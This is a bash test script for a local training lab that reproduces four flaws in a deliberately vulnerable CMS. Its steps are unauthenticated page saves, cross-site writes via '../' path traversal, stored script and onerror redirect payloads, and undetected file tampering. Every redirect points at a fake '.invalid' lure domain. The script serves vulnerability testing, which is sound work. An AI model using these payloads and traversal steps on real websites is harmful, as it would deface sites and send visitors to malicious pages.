#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の問題がそれぞれ再現することを確かめる（127.0.0.1 の手元環境専用）。
# 誘導先は架空のドメイン overseas-lure.example.invalid（.invalid は実在しない名前として予約されている）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24420}"
BASE_URL="http://127.0.0.1:${PORT}"
LURE_HOST="overseas-lure.example.invalid"
SITE_FILE="/srv/sites/college/distance/index.html"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# put_page <Authorization の値（空なら付けない）> <site> <path> <title> <body_html>
# HTTP ステータスを出力し、応答の本文は $TMP_DIR/put.json に置く。
put_page() {
  [[ $# -eq 5 ]] || fail "put_page needs 5 arguments, got $#"
  python3 -c 'import json, sys; print(json.dumps({"site": sys.argv[1], "path": sys.argv[2], "title": sys.argv[3], "body_html": sys.argv[4]}, ensure_ascii=False))' \
    "$2" "$3" "$4" "$5" > "$TMP_DIR/put_body.json"
  if [[ -n "$1" ]]; then
    curl -s -o "$TMP_DIR/put.json" -w '%{http_code}' -m 10 -X PUT -H "Content-Type: application/json" \
      -H "Authorization: $1" --data-binary @"$TMP_DIR/put_body.json" "${BASE_URL}/cms/api/pages"
  else
    curl -s -o "$TMP_DIR/put.json" -w '%{http_code}' -m 10 -X PUT -H "Content-Type: application/json" \
      --data-binary @"$TMP_DIR/put_body.json" "${BASE_URL}/cms/api/pages"
  fi
}

# get_page <URL のパス> <保存するファイル名>：HTTP ステータスを出力する
get_page() {
  curl -s -o "$TMP_DIR/$2" -w '%{http_code}' -m 5 "${BASE_URL}$1"
}

contains() {
  grep -qF -- "$2" "$TMP_DIR/$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/cms/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/cms/ready" 2>/dev/null || true)"
  # main の再現では service の識別子だけを見る（solution に当てたときに攻撃の段で落ちるように）
  if echo "$resp" | python3 -c 'import sys, json; d = json.load(sys.stdin); sys.exit(0 if d.get("service") == "jusnity-lab-d189-cms" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d189 did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi
code="$(get_page /college/ top.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /college/, got ${code}"
contains top.html "LAB-SITE-COLLEGE-TOP" || fail "college top page marker missing"
contains top.html 'href="/college/distance/"' || fail "college top page does not link to /college/distance/"

nonce="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

echo "=== [1] CMS entry: the page-save API accepts requests without a valid editor ==="
body="<meta http-equiv=\"refresh\" content=\"0;url=https://${LURE_HOST}/?lab=${nonce}\"><p>LAB-REPRO-L1-${nonce}</p>"
code="$(put_page "" college distance/index.html "通信教育課程（デモ）" "$body")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for an unauthenticated page save, got ${code}"
python3 -c 'import json, sys; d = json.load(open(sys.argv[1])); sys.exit(0 if d.get("updated_by") is None else 1)' "$TMP_DIR/put.json" \
  || fail "unauthenticated save unexpectedly reported an editor"
code="$(put_page "Bearer wrong_editor_token" college distance/index.html "通信教育課程（デモ）" "$body")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for a page save with a wrong token, got ${code}"
code="$(get_page /college/distance/ distance.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /college/distance/, got ${code}"
contains distance.html 'http-equiv="refresh"' || fail "redirect was not published"
contains distance.html "${LURE_HOST}/?lab=${nonce}" || fail "lure URL of this run was not published"
echo "REPRODUCED [1]: saves without/with a wrong token -> 200; /college/distance/ (linked from the top page) now redirects to ${LURE_HOST}."

echo "=== [2] Site scope: one site's editor (or ../ in the path) rewrites other sites ==="
code="$(put_page "Bearer editor_univ_demo_token" college notice/index.html "お知らせ（追加）" "<p>LAB-REPRO-L2A-${nonce}</p>")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 when the univ editor writes a college page, got ${code}"
code="$(get_page /college/notice/ notice.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /college/notice/, got ${code}"
contains notice.html "LAB-REPRO-L2A-${nonce}" || fail "cross-site page from the univ editor was not published"
code="$(put_page "Bearer editor_univ_demo_token" univ "../corp/index.html" "トップページ" "<p class=\"lab-id\">LAB-SITE-CORP-TOP</p><p>LAB-REPRO-L2B-${nonce}</p>")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for path ../corp/index.html, got ${code}"
code="$(get_page /corp/ corp.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /corp/, got ${code}"
contains corp.html "LAB-REPRO-L2B-${nonce}" || fail "path traversal did not reach the corp top page"
echo "REPRODUCED [2]: the univ editor wrote /college/notice/ and, via ../, the /corp/ top page (all 3 sites reachable from one CMS)."

echo "=== [3] Content: page bodies may contain redirects and scripts to an outside site ==="
body="<p>LAB-REPRO-L3-${nonce}</p><script>location.href='https://${LURE_HOST}/?lab=${nonce}'</script><img src=\"/college/x.png\" onerror=\"location='https://${LURE_HOST}/'\">"
code="$(put_page "Bearer editor_college_demo_token" college news/index.html "お知らせ" "$body")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for a page body with a script, got ${code}"
code="$(get_page /college/news/ news.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /college/news/, got ${code}"
contains news.html "<script>location.href='https://${LURE_HOST}/?lab=${nonce}'</script>" || fail "script was not published"
contains news.html "onerror=" || fail "event handler was not published"
echo "REPRODUCED [3]: an editor's page body with <script> and onerror redirects to ${LURE_HOST} is published as is."

echo "=== [4] Monitoring: a file changed outside the CMS stays published and nothing is recorded ==="
uid="$(docker compose exec -T cms sh -c "awk '/^Uid:/{print \$2}' /proc/1/status")"
[[ "$uid" =~ ^[0-9]+$ ]] || fail "could not read the cms process uid (got '${uid}')"
tamper="<meta http-equiv=\"refresh\" content=\"0;url=https://${LURE_HOST}/?tamper=${nonce}\"><!-- LAB-REPRO-L4-${nonce} -->"
docker compose exec -T -u "$uid" cms sh -c 'printf "%s\n" "$2" >> "$1" && grep -qF -- "$3" "$1"' \
  sh "$SITE_FILE" "$tamper" "LAB-REPRO-L4-${nonce}" || fail "could not append to ${SITE_FILE} as uid ${uid}"
docker compose exec -T -u "$uid" cms sh -c 'printf "%s\n" "$2" > "$1"' \
  sh "/srv/sites/college/distance/lab-dropped-${nonce}.html" "<p>LAB-REPRO-L4-DROP-${nonce}</p>" \
  || fail "could not drop a file as uid ${uid}"
sleep 12
code="$(get_page /college/distance/ distance2.html)"
[[ "$code" == "200" ]] || fail "expected 200 for /college/distance/ after tampering, got ${code}"
contains distance2.html "LAB-REPRO-L4-${nonce}" || fail "tampered content is no longer served"
code="$(get_page "/college/distance/lab-dropped-${nonce}.html" dropped.html)"
[[ "$code" == "200" ]] || fail "expected 200 for the dropped file, got ${code}"
contains dropped.html "LAB-REPRO-L4-DROP-${nonce}" || fail "dropped file content mismatch"
code="$(curl -s -o "$TMP_DIR/scan.json" -w '%{http_code}' -m 10 -X POST -H "X-Ops-Token: ops_demo_token" "${BASE_URL}/cms/ops/integrity-scan")"
[[ "$code" == "404" ]] || fail "expected 404 (no integrity scan) for /cms/ops/integrity-scan, got ${code}"
alerts="$(docker compose exec -T db psql -U postgres -d lab_cms -q -t -A -v ON_ERROR_STOP=1 -c "SELECT count(*) FROM lab_integrity_alerts")"
[[ "$alerts" == "0" ]] || fail "expected 0 rows in lab_integrity_alerts, got '${alerts}'"
echo "REPRODUCED [4]: 12s after a direct file change and a dropped file, both are still served; no integrity scan, lab_integrity_alerts=0."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
